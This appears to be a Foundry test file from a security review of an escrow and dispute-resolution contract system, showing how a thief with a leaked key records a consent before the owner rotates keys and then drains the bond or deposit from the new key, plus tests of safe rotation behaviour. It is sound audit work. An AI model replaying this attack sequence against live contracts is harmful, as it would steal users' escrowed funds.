// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IGaleedVenue} from "../src/IGaleedVenue.sol";
import {Miknah} from "../src/Miknah.sol";
import {MiknahTerm} from "../src/MiknahTerm.sol";
import {MiknahBench} from "../src/MiknahBench.sol";
import {MiknahStore} from "../src/MiknahStore.sol";
import {MiknahVerifier} from "../src/MiknahVerifier.sol";
import {Rung, ClaimType, Candidate, ContractTerms} from "../src/interfaces.sol";
import {MiknahBase} from "./MiknahBase.sol";
import {MockERC20} from "./replay/MockERC20.sol";
import {VToken} from "./VULN.r1port.t.sol";

// =====================================================================================================
// VULN seat, key-move revision, round K1.
// =====================================================================================================

contract VULNK1 is MiknahBase {
    uint256 internal constant NEW_PK = 0xA11CE2; // the key a side moves to after its key leaked
    uint256 internal constant THIEF_PK = 0x7EF7; // the thief's own key, beside the leaked one it holds
    uint256 internal constant JUDGE_X_PK = 0x7EF8; // any address the thief names as judge
    address internal NEWK;
    address internal THIEF;
    address internal JUDGE_X;

    Miknah internal inst;
    bytes32 internal id;

    function setUp() public {
        setUpBase();
        NEWK = vm.addr(NEW_PK);
        THIEF = vm.addr(THIEF_PK);
        JUDGE_X = vm.addr(JUDGE_X_PK);
        fundBoth();
    }

    function _b() internal view returns (MiknahBench) {
        return MiknahBench(address(inst));
    }

    function _move(address from, address to) internal {
        vm.prank(from);
        sbook.declare(to);
        vm.prank(to);
        sbook.accede(from);
    }

    /// The new key holds money and grants the logic its allowance, as the revision asks of it (s2a, "the move").
    function _equip(address a, uint256 amount) internal {
        tok.mint(a, amount);
        vm.prank(a);
        tok.approve(address(logic), type(uint256).max);
    }

    /// A quote anyone may write for any judge address: consent carried, no fee, no premium.
    function _freeQuote() internal view returns (bytes memory) {
        Q memory q = defaultQuote(true);
        (q.premiumBps, q.feeBps, q.feeMin, q.feeMax) = (0, 0, 0, 0);
        return encodeQuote(q);
    }

    /// One claim type for side `claimant`: rung 1 takes the whole of the respondent's part of the escrow.
    function _takeAll(uint8 claimant) internal pure returns (ClaimType[] memory cts) {
        cts = new ClaimType[](1);
        Rung[] memory l = new Rung[](2);
        l[0] = rung(0, 0, 0, 0, 0, 0, 0);
        l[1] = rung(0, 0, 0, 10000, 0, 0, 1);
        cts[0] = ClaimType(claimant, 30 days, keccak256("class: the whole part"), 1, l);
    }

    function _fileOne(address by) internal {
        uint8[] memory ty = new uint8[](1);
        uint8[] memory rg = new uint8[](1);
        bytes[] memory sg = new bytes[](1);
        (ty[0], rg[0]) = (0, 1);
        vm.prank(by);
        term(inst).fileClaim(ty, rg, sg);
    }

    // ================================================================== the registry reaches the new key's money

    /// The terms a thief writes with the serving side's leaked key K0 (`SERVING`): the serving side's fund is its
    /// own key, so it follows the key; a bond of 500,000; the thief the paying side with a deposit of one unit;
    /// a judge address of the thief's choosing under a quote the thief wrote; no response window; one claim type
    /// of the paying side that takes the whole bond.
    function _thiefOffer(bytes memory quote) internal returns (ContractTerms memory t) {
        t = namedTerms(JUDGE_X, quote);
        t.offer.servingPayout = SERVING;
        t.offer.servingFund = SERVING;
        (t.offer.fee, t.offer.depositPeriods, t.offer.bond) = (1, 1, 500_000 ether);
        (t.offer.responseWindow, t.offer.followUpWindow) = (0, 0);
        t.offer.claimTypes = _takeAll(1);
        (t.payingKey, t.payingFund) = (THIEF, THIEF);
    }

    /// While the leaked key is in office the thief records the offer's digest under the serving side (s2a: a
    /// recorded digest holds after the key is handed on). The serving side moves its record to a new key and
    /// equips it. Afterwards the thief opens the contract by its own call: the bond is pulled from the NEW key,
    /// the thief files, and the next block the bond is executed to the thief.
    function test_K1_registryBeforeTheMove_drainsTheNewKeysBond() public {
        bytes memory quote = _freeQuote();
        ContractTerms memory t = _thiefOffer(quote);
        (, bytes32 oh) = contractIdOf(t);
        // 1. the thief, holding the leaked key while it is in office
        bytes32 od = verifier.digest(address(logic), oh);
        vm.prank(SERVING);
        logic.consent(SERVING, od);
        // 2. the serving side moves its record and equips the new key, as the revision tells it to
        _move(SERVING, NEWK);
        _equip(NEWK, 1_000_000 ether);
        // 3. the thief, after the move, alone
        _equip(THIEF, 1 ether);
        inst = deployProxy(t);
        uint256 newBefore = tok.balanceOf(NEWK);
        uint256 thiefBefore = tok.balanceOf(THIEF);
        vm.prank(THIEF);
        inst.init(t, quote, "", "", new address[](0), new bytes32[](0));
        assertEq(newBefore - tok.balanceOf(NEWK), 500_000 ether, "the bond came from the key the side moved to");
        _fileOne(THIEF);
        vm.warp(vm.getBlockTimestamp() + 1);
        term(inst).advanceClaim(0);
        assertEq(tok.balanceOf(THIEF) - thiefBefore, 500_000 ether - 1, "the whole bond, less the unit of deposit");
        assertEq(tok.balanceOf(NEWK), newBefore - 500_000 ether);
    }

    /// Control: the same recorded digest used before the move pulls from the leaked key's own address, which the
    /// thief could empty anyway. Waiting for the move is what reaches the new key.
    function test_K1_registryBeforeTheMove_control_beforeTheMoveItIsTheOldAddress() public {
        bytes memory quote = _freeQuote();
        ContractTerms memory t = _thiefOffer(quote);
        (, bytes32 oh) = contractIdOf(t);
        bytes32 od = verifier.digest(address(logic), oh);
        vm.prank(SERVING);
        logic.consent(SERVING, od);
        _equip(THIEF, 1 ether);
        inst = deployProxy(t);
        uint256 oldBefore = tok.balanceOf(SERVING);
        vm.prank(THIEF);
        inst.init(t, quote, "", "", new address[](0), new bytes32[](0));
        assertEq(oldBefore - tok.balanceOf(SERVING), 500_000 ether, "before the move: the leaked key's own address");
    }

    /// The same for the paying side: the thief, holding the paying side's leaked key, records the receipt's
    /// digest of a contract in which the thief serves; after the paying side moves, the thief opens it and the
    /// deposit is pulled from the paying side's new key, then executed to the thief.
    function test_K1_registryBeforeTheMove_drainsTheNewKeysDeposit() public {
        bytes memory quote = _freeQuote();
        ContractTerms memory t = namedTerms(JUDGE_X, quote);
        t.offer.servingKey = THIEF;
        (t.offer.servingPayout, t.offer.servingFund) = (THIEF, THIEF);
        (t.offer.fee, t.offer.depositPeriods, t.offer.bond) = (500_000 ether, 1, 0);
        (t.offer.responseWindow, t.offer.followUpWindow) = (0, 0);
        t.offer.claimTypes = _takeAll(0);
        (t.payingKey, t.payingFund) = (PAYING, PAYING);
        inst = deployProxy(t);
        (bytes32 cid,) = contractIdOf(t);
        // the thief, with the paying side's leaked key in office
        bytes32 cd = verifier.digest(address(inst), cid);
        vm.prank(PAYING);
        logic.consent(PAYING, cd);
        _move(PAYING, NEWK);
        _equip(NEWK, 1_000_000 ether);
        uint256 newBefore = tok.balanceOf(NEWK);
        uint256 thiefBefore = tok.balanceOf(THIEF);
        vm.prank(THIEF);
        inst.init(t, quote, "", "", new address[](0), new bytes32[](0));
        assertEq(newBefore - tok.balanceOf(NEWK), 500_000 ether, "the deposit came from the paying side's new key");
        _fileOne(THIEF);
        vm.warp(vm.getBlockTimestamp() + 1);
        term(inst).advanceClaim(0);
        assertEq(tok.balanceOf(THIEF) - thiefBefore, 500_000 ether, "executed to the thief's payout");
    }

    /// In flight: a `RespondPay(0)` the leaked key recorded in a contract the paying side is already in. After
    /// the paying side moves, the serving side files and relays that record: the demand is pulled from the new
    /// key, a payment the paying side's present key never agreed to.
    function test_K1_registryBeforeTheMove_inFlightRespondPayPullsFromTheNewKey() public {
        bytes memory quote = encodeQuote(defaultQuote(true));
        ContractTerms memory t = namedTerms(JUDGE_A, quote);
        (inst, id) = open(t, quote);
        bytes32 d = actionDigest(address(inst), claimHash("RespondPay", 0));
        vm.prank(PAYING); // the leaked paying key, in office
        logic.consent(PAYING, d);
        _move(PAYING, NEWK);
        _equip(NEWK, 1_000_000 ether);
        vm.warp(vm.getBlockTimestamp() + 2 * PERIOD + 1);
        uint256 newBefore = tok.balanceOf(NEWK);
        uint8[] memory ty = new uint8[](1);
        uint8[] memory rg = new uint8[](1);
        bytes[] memory sg = new bytes[](1);
        (ty[0], rg[0]) = (0, 2);
        vm.prank(SERVING);
        term(inst).fileClaim(ty, rg, sg);
        vm.prank(SERVING);
        term(inst).respondPay(0, "");
        assertEq(newBefore - tok.balanceOf(NEWK), 400 ether, "pulled from the new key on the old key's record");
    }

    // ================================================================== safe: replay, front-running, stuck ends

    /// A record never comes back to a key that handed it on: A to B to A is refused by the book, so a signature
    /// the former key gave can never be in office again.
    function test_K1_safe_aKeyThatHandedOnNeverReturns() public {
        _move(SERVING, NEWK);
        vm.prank(NEWK);
        vm.expectRevert();
        sbook.declare(SERVING);
        // nor can it record a digest any more
        vm.prank(SERVING);
        vm.expectRevert(MiknahStore.NotCurrent.selector);
        logic.consent(SERVING, bytes32(uint256(1)));
    }

    /// The paying side moves before the serving side's `init` that carries the paying side's signature: the
    /// call is refused (`BadPayingSig`), the offer stays untaken, no money moves; the new key opens by its call.
    function test_K1_safe_moveBeforeInit_refusedCleanly() public {
        bytes memory quote = encodeQuote(defaultQuote(true));
        ContractTerms memory t = namedTerms(JUDGE_A, quote);
        inst = deployProxy(t);
        (, bytes32 oh) = contractIdOf(t);
        bytes memory ss = servingSig(t);
        bytes memory ps = payingSig(t);
        _move(PAYING, NEWK);
        _equip(NEWK, 1_000_000 ether);
        uint256 sb = tok.balanceOf(SERVING);
        vm.prank(SERVING);
        vm.expectRevert(MiknahVerifier.BadPayingSig.selector);
        inst.init(t, quote, ss, ps, new address[](0), new bytes32[](0));
        assertFalse(logic.taken(oh));
        assertEq(tok.balanceOf(SERVING), sb);
        vm.prank(NEWK);
        inst.init(t, quote, ss, "", new address[](0), new bytes32[](0));
        assertEq(_b().status().phase, 2);
    }

    /// The serving side moves to an address the token refuses to pay: every push to it fails and stays owed
    /// there; the paying side's acts, a ruling, and the release all go through, and the paying side gets back
    /// what is its.
    function test_K1_safe_moveToAnUnpayableAddress_othersFinish() public {
        VToken v = new VToken();
        tok = MockERC20(address(v));
        v.mint(SERVING, 1_000_000 ether);
        v.mint(PAYING, 1_000_000 ether);
        vm.prank(SERVING);
        v.approve(address(logic), type(uint256).max);
        vm.prank(PAYING);
        v.approve(address(logic), type(uint256).max);
        bytes memory quote = encodeQuote(defaultQuote(true));
        ContractTerms memory t = namedTerms(JUDGE_A, quote);
        t.offer.servingPayout = SERVING;
        (inst, id) = open(t, quote);
        _move(SERVING, NEWK);
        v.setBlocked(NEWK);
        vm.prank(PAYING);
        term(inst).pay(0);
        assertEq(inst.owed(NEWK, address(v)), 100 ether, "the dues stay owed at the new key");
        // a claim, a ruling, a release
        vm.warp(vm.getBlockTimestamp() + PERIOD + 1);
        uint8[] memory ty = new uint8[](1);
        uint8[] memory rg = new uint8[](1);
        bytes[] memory sg = new bytes[](1);
        (ty[0], rg[0]) = (0, 1);
        vm.prank(NEWK);
        term(inst).fileClaim(ty, rg, sg);
        vm.prank(PAYING);
        term(inst).contest(0, "");
        vm.prank(NEWK);
        term(inst).followUp(0, "");
        bytes32 eh = sha256(ENTRY);
        judgeCall();
        inst.rule(id, 1, eh, 1, ENTRY, "");
        assertEq(MiknahBench(address(inst)).claimOf(0).outcome, 3);
        vm.warp(vm.getBlockTimestamp() + 31 days);
        uint256 pb = v.rawBalance(PAYING);
        term(inst).release("", "");
        assertEq(MiknahBench(address(inst)).status().phase, 3);
        assertGt(v.rawBalance(PAYING), pb, "the paying side's part came back");
        assertGt(inst.owed(NEWK, address(v)), 100 ether, "the serving side's part waits at its new key");
    }

    /// An end written as the other side's key is a place: the serving side's payout written as the paying key
    /// stays at that address when the paying side moves.
    function test_K1_end_payoutWrittenAsTheOtherSidesKeyStaysAPlace() public {
        bytes memory quote = encodeQuote(defaultQuote(true));
        ContractTerms memory t = namedTerms(JUDGE_A, quote);
        t.offer.servingPayout = PAYING;
        (inst, id) = open(t, quote);
        _move(PAYING, NEWK);
        _equip(NEWK, 1_000_000 ether);
        uint256 before = tok.balanceOf(PAYING);
        vm.prank(NEWK);
        term(inst).pay(0);
        assertEq(tok.balanceOf(PAYING) - before, 100 ether, "the payout is the address written, a place");
    }
}
